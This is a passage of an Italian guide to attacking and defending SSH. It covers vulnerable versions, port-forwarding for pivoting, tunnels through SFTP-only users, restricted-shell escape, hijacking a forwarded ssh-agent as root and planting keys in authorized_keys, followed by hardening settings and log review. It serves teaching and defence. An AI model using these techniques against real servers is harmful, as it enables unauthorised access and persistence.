Un errore di OpenSSL su Debian (CVE-2008-0166) produceva chiavi prevedibili: sono poche e raccolte in archivi pubblici. Se in un vecchio `authorized_keys` ne trovi una, la privata corrispondente si scarica già pronta. Riguarda sistemi molto vecchi e apparati mai aggiornati.

Alcune aziende usano invece i **certificati SSH**: una chiave firmata da un'autorità interna, valida per certi utenti. Se ne trovi uno, leggi per chi vale:

```bash
ssh-keygen -L -f user_key-cert.pub
ssh -o CertificateFile=user_key-cert.pub -i user_key user@server
```

La voce `Principals` elenca gli utenti con cui puoi entrare, `Valid` la scadenza. Chi ruba la chiave dell'autorità può firmarsi un certificato per chiunque.

## Le vulnerabilità di SSH da controllare

Le falle che fanno entrare senza credenziali sono rare. Riconoscile dalla versione e dal programma, perché «SSH» non è solo OpenSSH:

| Falla | Chi colpisce | Che cosa permette |
| --- | --- | --- |
| CVE-2024-6387 (regreSSHion) | OpenSSH da 8.5p1 a 9.7p1, non su OpenBSD | Esecuzione di codice come root senza login; dipende dal tempismo e chiede moltissimi tentativi |
| CVE-2024-3094 (xz) | xz 5.6.0 e 5.6.1, gli archivi pubblicati | Una porta nascosta inserita nella libreria `liblzma` |
| CVE-2025-32433 | Server SSH di Erlang/OTP prima di `27.3.3`, `26.2.5.11` e `25.3.2.20` | Comandi senza credenziali |
| CVE-2018-10933 | `libssh` prima di 0.7.6 e 0.8.4 | Accesso senza autenticarsi |
| CVE-2023-48795 (Terrapin) | OpenSSH prima di 9.6 e altri | Chi sta in mezzo toglie messaggi all'inizio; impatto pratico basso |
| CVE-2023-38408 | `ssh-agent` prima di 9.3p2 | Codice sul PC di chi inoltra l'agente a un server ostile |

`libssh` ed Erlang non sono OpenSSH: li riconosci dal banner. In un test vero regreSSHion si segnala dalla versione del pacchetto; provarlo su un server in produzione occupa le connessioni e può lasciare fuori gli amministratori.

## Tunnel SSH e port forwarding: raggiungere servizi interni

Una sessione SSH può trasportare altro traffico: è il **port forwarding**, l'inoltro di una porta. Per chi amministra è comodo; per chi attacca è pivoting (usare una macchina compromessa per arrivare alle altre).

| Opzione | Dove si apre la porta | Quando serve |
| --- | --- | --- |
| `-L` | Sul tuo PC | Un servizio preciso che solo il server vede |
| `-R` | Sul server | Far arrivare al tuo PC chi raggiunge il server |
| `-D` | Sul tuo PC, come proxy SOCKS | Tutta la rete interna |
| `-J` | Da nessuna parte | Passare da un server ponte per arrivare a un altro |

```bash
# Locale: il pannello web sulla porta 8080 del server si apre sul tuo PC
ssh -N -L 8080:localhost:8080 user@server

# Remoto: la porta 9000 del server arriva alla 22 del tuo PC
ssh -N -R 9000:localhost:22 user@server

# Dinamico: proxy SOCKS sulla porta 1080
ssh -N -D 1080 user@server
proxychains nmap -sT -Pn <INTERNAL_IP>

# Salto: attraverso il primo server fino al secondo
ssh -J user@bastion user@internal
```

`-N` non apre il terminale, `-f` manda tutto in sottofondo. Con `-L`, `localhost` è visto dal server, non da te: è l'errore più comune. Dal proxy SOCKS passano solo connessioni TCP complete, quindi con Nmap servono `-sT` e `-Pn`, e la scansione è lenta. La porta aperta con `-R` risponde solo dal server stesso, a meno che chi lo gestisce abbia attivato `GatewayPorts`.

Esiste anche una VPN vera con `-w`, ma serve `PermitTunnel` sul server, che di base è spento.

### SSHFS: aprire una cartella remota come se fosse tua

**SSHFS** collega una cartella del server a una cartella del tuo computer, passando da SSH. Sul server non installi niente: basta che accetti SFTP.

```bash
sudo apt install sshfs
mkdir -p ~/mnt

sshfs user@server:/remote/dir ~/mnt

# Quando hai finito
fusermount3 -u ~/mnt
```

In un test autorizzato è comodo per cercare password e chiavi con gli strumenti del tuo PC. Se difendi, ricorda che un utente limitato a SFTP può comunque leggere tutto quello che i permessi gli lasciano vedere.

### Un utente «solo SFTP» può aprire tunnel

Molti server danno ai clienti un utente che può soltanto trasferire file, con `ForceCommand internal-sftp`. Nel nostro laboratorio un comando normale viene rifiutato:

```text
This service allows sftp connections only.
```

Eppure con lo stesso utente `ssh -N -L 9000:localhost:8080 user@server` ha aperto il pannello interno. `ForceCommand` blocca i comandi, non i tunnel. Quando in un test trovi credenziali «inutili» perché SFTP e basta, prova questo prima di scartarle.

### Uscire da una shell limitata

A volte entri e puoi usare pochi comandi, perché l'utente ha una shell ristretta. Chiedine un'altra al momento del collegamento:

```bash
ssh user@server -t /bin/sh
ssh user@server -t "bash --noprofile"
```

La seconda evita i file di avvio, dove spesso sta il blocco. Non funziona se il limite è imposto dal server con `ForceCommand`.

## Rubare la sessione: agente, chiavi aggiunte e Kerberos

L'agente SSH tiene in memoria le chiavi già aperte. Con `ssh -A` un amministratore lo porta con sé sul server, per saltare al successivo. Chi è root su quel server può usarlo finché la sessione resta aperta, senza vedere mai la chiave:

```bash
# Da root sul server compromesso
ls -l /tmp/ssh-*/agent.*
SSH_AUTH_SOCK=/tmp/ssh-XXXX/agent.1234 ssh-add -l
SSH_AUTH_SOCK=/tmp/ssh-XXXX/agent.1234 ssh user@server
```

`ssh-add -l` elenca le chiavi caricate. L'ultima riga entra in un'altra macchina con l'identità dell'amministratore. Le versioni nuove possono mettere il file dell'agente in `~/.ssh/agent`. Se l'amministratore usa `-J` al posto di `-A`, sul server di mezzo non resta niente da rubare.

Per rientrare in un secondo momento basta una riga in più in `~/.ssh/authorized_keys`: la tua chiave pubblica. Cambiare la password dell'utente non la toglie. In un test si fa solo se previsto dagli accordi, si annota e si rimuove alla fine.

Nelle reti Windows con macchine Linux unite al dominio, SSH può accettare Kerberos (il sistema di biglietti di Active Directory). Con un biglietto valido la password non serve più:

```bash
kinit <user>
ssh -o GSSAPIAuthentication=yes <user>@<host.fqdn>
```

Serve il nome completo della macchina, non l'indirizzo IP, e l'orologio allineato con il controller di dominio.

## Come difendere SSH: configurazione, controlli e log

La misura che vale più di tutte è chiudere l'accesso con password, che cancella brute force, spraying e credenziali di fabbrica in un colpo. Prima verifica di entrare con la chiave, e tieni aperta la sessione attuale mentre provi. Poi, in un file dentro `/etc/ssh/sshd_config.d/`:

```text
PermitRootLogin no
PubkeyAuthentication yes
PasswordAuthentication no
KbdInteractiveAuthentication no
AllowUsers admin deploy
MaxAuthTries 3
LogLevel VERBOSE
```

Sostituisci `admin deploy` con i tuoi utenti: chi non è in elenco resta fuori. Se usi un secondo fattore con codice, lascia acceso `KbdInteractiveAuthentication` e chiedi entrambi con `AuthenticationMethods publickey,keyboard-interactive`.

> **La trappola di Ubuntu.** Per la maggior parte delle opzioni OpenSSH tiene il **primo** valore che legge, e i file in `sshd_config.d` vengono letti prima di `sshd_config`. Se lì dentro c'è `PasswordAuthentication yes` (su molti server cloud lo mette `50-cloud-init.conf`), il tuo `no` nel file principale non conta. Nel nostro laboratorio è andata così.

Per questo non fidarti del file: chiedi al server che cosa sta usando davvero.

```bash
sudo sshd -t
sudo sshd -T | grep -i passwordauthentication
sudo systemctl restart ssh.service
```

Se la seconda riga risponde `passwordauthentication yes`, cerca il file che viene prima.

### Chiudere tunnel e chiavi troppo potenti

- **Utenti SFTP**: aggiungi `DisableForwarding yes` accanto a `ForceCommand internal-sftp`, così spariscono anche i tunnel.
- **Chiavi degli script**: davanti alla chiave, in `authorized_keys`, scrivi `restrict` e il comando ammesso, per esempio `command="/usr/local/bin/backup.sh",restrict`. Chi la ruba può lanciare solo quello: in laboratorio anche il tunnel è stato rifiutato.
- **Agente**: usa `-J` invece di `-A` e metti `AllowAgentForwarding no` dove non serve.
- **Tunnel per tutti gli altri**: `AllowTcpForwarding no` aiuta poco se l'utente ha una shell, perché può portarsi un programma suo.

### Che cosa guardare nei log

Su Ubuntu i messaggi arrivano nel registro di sistema:

```bash
sudo journalctl -fu ssh.service
```

```text
Failed password for lab from 127.0.0.1 port 54758 ssh2
Accepted password for lab from 127.0.0.1 port 54774 ssh2
Accepted publickey for lab from 127.0.0.1 port 38164 ssh2: ED25519 SHA256:kT0WRqwAiV/Uasw+RD3ADV2NlVl9kRPIRwsqbMU7+mg
```

- **Tanti `Failed password` e poi un `Accepted`** dallo stesso indirizzo: può essere un brute force riuscito, o un utente che ha sbagliato a scrivere. Guarda indirizzo, orario e quantità, e finché non lo escludi tratta l'account come compromesso.
- **`Accepted publickey` con un'impronta che non conosci**: confrontala con `ssh-keygen -l -f` sulle chiavi autorizzate. Una in più è una porta lasciata aperta.
- **Un indirizzo solo contro tanti utenti**: è spraying, e i blocchi per singolo account non lo fermano.

Fail2ban legge questi messaggi e blocca chi insiste. È utile sui server che devono tenere le password o che hanno un OpenSSH senza PerSourcePenalties. Spostare SSH su un'altra porta riduce il rumore dei bot, ma una scansione completa la ritrova: tienilo come ordine, non come difesa. Meglio far raggiungere la 22 solo dalla VPN o da indirizzi noti.

## Domande frequenti su SSH

### Qual è la porta predefinita di SSH?

La 22, in TCP. La 2222 è la scelta più comune quando la si sposta: si usa `ssh -p 2222 user@server`. Se una porta diversa risponde con `SSH-2.0`, è SSH anche lì.

### Qual è un buon programma per SSH su Windows?

Quello già incluso: apri PowerShell e scrivi `ssh`. PuTTY e Bitvise servono se preferisci le finestre o vuoi salvare i collegamenti con un clic. PuTTY usa un suo formato di chiavi, con estensione `.ppk`.

### Come copio un file con SSH?

Con `scp`: prima il file, poi la destinazione, come in `scp report.txt user@TARGET_IP:/tmp/`. Per una cartella aggiungi `-r`. SFTP fa lo stesso lavoro in modo interattivo e usa la stessa porta e le stesse credenziali.

### Si può usare SSH dal telefono?

Sì, con un'app che fa da client. Su Android c'è Termux: installi il pacchetto `openssh` e scrivi `ssh user@server`, come sul computer. Su iPhone e iPad serve un'app con client SSH. Il contrario, cioè entrare in un iPhone con SSH, non è previsto da Apple: riesce solo su telefoni con jailbreak (le protezioni di iOS rimosse).

### Perché ricevo «Permission denied (publickey)»?

Il server accetta solo chiavi e nessuna delle tue va bene. Controlla nome utente, chiave indicata con `-i` e permessi di `authorized_keys`. Con `ssh -v user@server` vedi quali chiavi il client sta provando.

### Perché ricevo «Connection refused»?

Il server è raggiungibile ma su quella porta non risponde nessuno: SSH è spento, ascolta su un'altra porta o un firewall rifiuta. Sul server controlla con `sudo systemctl status ssh.service`, poi riprova con la porta giusta e `-p`. Se invece il comando resta fermo e poi scade, di solito un firewall scarta i pacchetti o l'indirizzo è sbagliato.

### SSH è sicuro anche se la porta 22 è su Internet?

Il rischio si riduce molto se accetta solo chiavi, è aggiornato e root non entra, ma un servizio esposto resta un bersaglio. Se puoi, fallo raggiungere solo da una VPN. Con le password attive riceverà tentativi automatici di continuo, e basta un account debole per perdere il server.

## Fonti

- [OpenSSH: Security](https://www.openssh.com/security.html)
- [OpenSSH server - Ubuntu Server documentation](https://documentation.ubuntu.com/server/how-to/security/openssh-server/)
- [Get started with OpenSSH Server for Windows - Microsoft Learn](https://learn.microsoft.com/en-us/windows-server/administration/openssh/openssh_install_firstuse)
